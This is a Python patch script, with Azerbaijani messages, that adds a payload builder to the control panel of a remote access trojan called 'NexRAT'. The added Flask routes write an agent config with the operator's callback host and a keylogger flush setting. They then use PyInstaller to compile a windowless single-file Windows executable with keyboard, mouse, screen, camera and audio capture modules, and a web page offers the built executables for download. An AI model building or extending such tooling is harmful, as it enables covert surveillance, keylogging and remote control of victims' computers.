#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""NexRAT: builder funksiyasini servere elave edir."""
import os
import sys

SERVER = r"C:\nexrat\server"
APP = os.path.join(SERVER, "app.py")
PANEL = os.path.join(SERVER, "templates", "panel.html")
BUILDER = os.path.join(SERVER, "templates", "builder.html")

try:
    src = open(APP, encoding="utf-8").read()
except FileNotFoundError:
    print("app.py tapilmadi: " + APP)
    sys.exit(1)

ORIG = src


def rep(old, new, label):
    global src
    if old in src:
        src = src.replace(old, new, 1)
        print("[+] " + label)
        return
    if new.strip() and new.strip() in src:
        print("[=] " + label + " (artiq var)")
        return
    print("[!] " + label + " - anchor tapilmadi, dayandirildi")
    sys.exit(1)


rep("import os\nimport sqlite3\nimport threading",
    "import os\nimport sqlite3\nimport subprocess\nimport sys\nimport threading",
    "importlar")

rep("from flask import Flask, jsonify, redirect, render_template, request, session, url_for",
    "from flask import Flask, jsonify, redirect, render_template, request, send_file, session, url_for",
    "flask importu")

rep('DB_PATH = os.path.join(BASE_DIR, "nexrat.db")',
    'DB_PATH = os.path.join(BASE_DIR, "nexrat.db")\n\n'
    'ROOT_DIR = os.path.dirname(BASE_DIR)\n'
    'AGENT_DIR = os.path.join(ROOT_DIR, "agent")\n'
    'AGENT_CONFIG = os.path.join(AGENT_DIR, "config.py")\n'
    'DIST_DIR = os.path.join(ROOT_DIR, "dist")\n'
    'BUILD_DIR = os.path.join(ROOT_DIR, "build")\n'
    'SPEC_DIR = os.path.join(ROOT_DIR, "builder")\n'
    'JOBS = {}\n'
    'BUILD_LOCK = threading.Lock()',
    "sabitler")

ROUTES = r'''
# ----------------------------- BUILDER -----------------------------
@app.route("/builder")
@login_required
def builder_page():
    return render_template("builder.html")


@app.route("/api/buildinfo")
@login_required
def api_buildinfo():
    host, port = "192.168.1.76", "8000"
    try:
        with open(AGENT_CONFIG, encoding="utf-8") as f:
            for line in f:
                if line.strip().startswith("SERVER_URL"):
                    body = line.split("=", 1)[1].strip().strip('"').split("://", 1)[-1]
                    if ":" in body:
                        host, port = body.rsplit(":", 1)
                    else:
                        host = body
                    break
    except Exception:
        pass
    return jsonify({"host": host, "port": port, "key": AGENT_KEY})


def _build_worker(job_id, host, port, key, name):
    job = JOBS[job_id]
    try:
        with open(AGENT_CONFIG, "w", encoding="utf-8") as f:
            f.write('SERVER_URL = "http://%s:%s"\n' % (host, port))
            f.write('AGENT_KEY = "%s"\n' % key)
            f.write("RECONNECT_DELAY = 10\nKEYLOG_FLUSH = 5\n")
        job["log"].append("[+] config.py yazildi: http://%s:%s" % (host, port))

        cmd = [sys.executable, "-m", "PyInstaller", "--noconfirm", "--clean", "--onefile",
               "--noconsole", "--name", name, "--distpath", DIST_DIR, "--workpath", BUILD_DIR,
               "--specpath", SPEC_DIR, "--paths", AGENT_DIR,
               "--hidden-import", "pynput.keyboard._win32",
               "--hidden-import", "pynput.mouse._win32",
               "--hidden-import", "sounddevice", "--hidden-import", "cv2",
               "--hidden-import", "mss",
               "--collect-submodules", "engineio", "--collect-submodules", "socketio",
               os.path.join(AGENT_DIR, "agent.py")]
        job["log"].append("[*] PyInstaller baslayir...")
        p = subprocess.Popen(cmd, cwd=AGENT_DIR, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, text=True, bufsize=1)
        for line in p.stdout:
            job["log"].append(line.rstrip())
        p.wait()

        exe = os.path.join(DIST_DIR, name + ".exe")
        if p.returncode == 0 and os.path.exists(exe):
            job["state"] = "done"
            job["exe"] = name + ".exe"
            job["log"].append("[+] HAZIR: " + exe)
        else:
            job["state"] = "error"
            job["log"].append("[-] Build ugursuz, kod %s" % p.returncode)
    except Exception as e:
        job["state"] = "error"
        job["log"].append("[-] " + repr(e))
    finally:
        BUILD_LOCK.release()


@app.route("/builder/start", methods=["POST"])
@login_required
def builder_start():
    if not BUILD_LOCK.acquire(blocking=False):
        return jsonify({"error": "Artiq build gedir, gozle"}), 409
    host = (request.form.get("host") or "").strip()
    port = (request.form.get("port") or "8000").strip()
    key = (request.form.get("key") or "").strip()
    raw = request.form.get("name") or "NexAgent"
    name = "".join(c for c in raw if c.isalnum() or c in "_-") or "NexAgent"
    if not host or not port.isdigit() or not key:
        BUILD_LOCK.release()
        return jsonify({"error": "host / port / key bos ola bilmez"}), 400
    job_id = uuid.uuid4().hex[:12]
    JOBS[job_id] = {"state": "running", "exe": None,
                    "log": ["[*] Basladi: %s:%s -> %s" % (host, port, name)]}
    threading.Thread(target=_build_worker, args=(job_id, host, port, key, name), daemon=True).start()
    return jsonify({"id": job_id})


@app.route("/builder/status/<job_id>")
@login_required
def builder_status(job_id):
    return jsonify(JOBS.get(job_id) or {"state": "error", "log": ["job yoxdur"], "exe": None})


@app.route("/builder/download/<name>")
@login_required
def builder_download(name):
    path = os.path.join(DIST_DIR, os.path.basename(name))
    if not os.path.exists(path):
        return "Fayl yoxdur", 404
    return send_file(path, as_attachment=True)


@app.route("/builder/recent")
@login_required
def builder_recent():
    out = []
    if os.path.isdir(DIST_DIR):
        files = sorted(os.listdir(DIST_DIR),
                       key=lambda x: os.path.getmtime(os.path.join(DIST_DIR, x)), reverse=True)
        for f in files[:10]:
            if f.lower().endswith(".exe"):
                out.append({"name": f,
                            "size": round(os.path.getsize(os.path.join(DIST_DIR, f)) / 1048576, 2)})
    return jsonify(out)

'''

rep('if __name__ == "__main__":', ROUTES + '\nif __name__ == "__main__":', "builder route-lari")

# --- panel.html: Builder linki ---
try:
    p = open(PANEL, encoding="utf-8").read()
except FileNotFoundError:
    print("[!] panel.html tapilmadi")
    sys.exit(1)

old_foot = '<button id="btnRefresh" class="ghost">Yenile</button><a href="/logout" class="ghost">Cixis</a>'
new_foot = '<button id="btnRefresh" class="ghost">Yenile</button><a href="/builder" class="ghost">Builder</a><a href="/logout" class="ghost">Cixis</a>'
if old_foot in p:
    open(PANEL, "w", encoding="utf-8").write(p.replace(old_foot, new_foot, 1))
    print("[+] panel.html linki")
elif "/builder" in p:
    print("[=] panel.html linki (artiq var)")
else:
    print("[!] panel.html anchor tapilmadi")
    sys.exit(1)

# --- builder.html ---
HTML = r'''<!doctype html>
<html lang="az">
<head>
<meta charset="utf-8">
<title>NexRAT - Builder</title>
<link rel="stylesheet" href="/static/panel.css">
<style>
body{overflow:auto;background:#0a0c10}
.wrap{max-width:820px;margin:0 auto;padding:24px}
h1{font-size:18px;letter-spacing:3px;color:#4fd1c5;margin:0 0 4px}
.sub{color:#5c6779;font-size:12px;margin-bottom:18px}
.card{background:#11151c;border:1px solid #1e2530;border-radius:10px;padding:18px;margin-bottom:16px}
label{display:block;font-size:11px;letter-spacing:1px;text-transform:uppercase;color:#5c6779;margin:12px 0 5px}
.w100{width:100%}
.two{display:flex;gap:12px}.two>div{flex:1}
pre{height:300px;overflow:auto;margin:0;background:#05070a;border:1px solid #1b2330;border-radius:8px;padding:10px;font:12px Consolas,monospace;color:#9ae6b4;white-space:pre-wrap}
.dl{display:block;margin-top:12px;padding:12px;background:#4fd1c5;color:#06231f;border-radius:6px;text-align:center;font-weight:700;text-decoration:none}
table{width:100%;border-collapse:collapse;font-size:12px}
td{padding:6px 0;border-bottom:1px solid #161d27}
td a{color:#7dd3fc}
.hint{font-size:11px;color:#5c6779;margin-top:5px}
</style>
</head>
<body>
<div class="wrap">
<h1>NEXRAT BUILDER</h1>
<div class="sub">Hedef unvanini yaz, exe-ni yig, yukle. <a href="/" style="color:#7dd3fc">Panele qayit</a></div>

<div class="card">
  <label>Server unvani (IP / DDNS)</label>
  <input id="host" class="w100" placeholder="192.168.1.76">
  <div class="two">
    <div><label>Port</label><input id="port" class="w100" value="8000"></div>
    <div><label>Fayl adi</label><input id="name" class="w100" value="NexAgent"></div>
  </div>
  <label>Agent key (server ile eyni olmali)</label>
  <input id="key" class="w100">
  <div class="hint">LAN: 192.168.1.76 - Internet: DDNS unvani yaz</div>
  <button id="go" style="width:100%;margin-top:16px" onclick="start()">BUILD ET</button>
  <div id="dzone"></div>
</div>

<div class="card"><label>Jurnal</label><pre id="log">Gozlenilir...</pre></div>
<div class="card"><label>Son buildler</label><table id="recent"></table></div>
</div>

<script>
async function info(){
  const j = await (await fetch('/api/buildinfo')).json();
  document.getElementById('host').value = j.host;
  document.getElementById('port').value = j.port;
  document.getElementById('key').value = j.key;
}
async function start(){
  const host = document.getElementById('host').value.trim();
  const port = document.getElementById('port').value.trim();
  const key  = document.getElementById('key').value.trim();
  const name = document.getElementById('name').value.trim() || 'NexAgent';
  if(!host || !port || !key){ alert('Host, port ve key bos ola bilmez'); return; }
  document.getElementById('go').disabled = true;
  document.getElementById('dzone').innerHTML = '';
  document.getElementById('log').textContent = 'Basladi...';
  const fd = new FormData();
  fd.append('host', host); fd.append('port', port); fd.append('key', key); fd.append('name', name);
  const r = await fetch('/builder/start', {method:'POST', body:fd});
  const j = await r.json();
  if(j.error){ alert(j.error); document.getElementById('go').disabled = false; return; }
  poll(j.id);
}
async function poll(id){
  const j = await (await fetch('/builder/status/' + id)).json();
  const el = document.getElementById('log');
  el.textContent = j.log.join('\n'); el.scrollTop = el.scrollHeight;
  if(j.state === 'done'){
    document.getElementById('go').disabled = false;
    document.getElementById('dzone').innerHTML = '<a class="dl" href="/builder/download/' + j.exe + '">YUKLE: ' + j.exe + '</a>';
    recent();
  } else if(j.state === 'error'){
    document.getElementById('go').disabled = false;
  } else { setTimeout(function(){ poll(id); }, 1000); }
}
async function recent(){
  const j = await (await fetch('/builder/recent')).json();
  document.getElementById('recent').innerHTML = j.length
    ? j.map(function(x){ return '<tr><td>' + x.name + '</td><td>' + x.size + ' MB</td><td><a href="/builder/download/' + x.name + '">yukle</a></td></tr>'; }).join('')
    : '<tr><td>hele yoxdur</td></tr>';
}
info(); recent();
</script>
</body>
</html>
'''

open(BUILDER, "w", encoding="utf-8").write(HTML)
print("[+] builder.html yazildi")

open(APP + ".bak", "w", encoding="utf-8").write(ORIG)
open(APP, "w", encoding="utf-8").write(src)
print("[+] app.py yazildi (ehtiyat: app.py.bak)")
print("\nBitdi. Indi yoxlama apar.")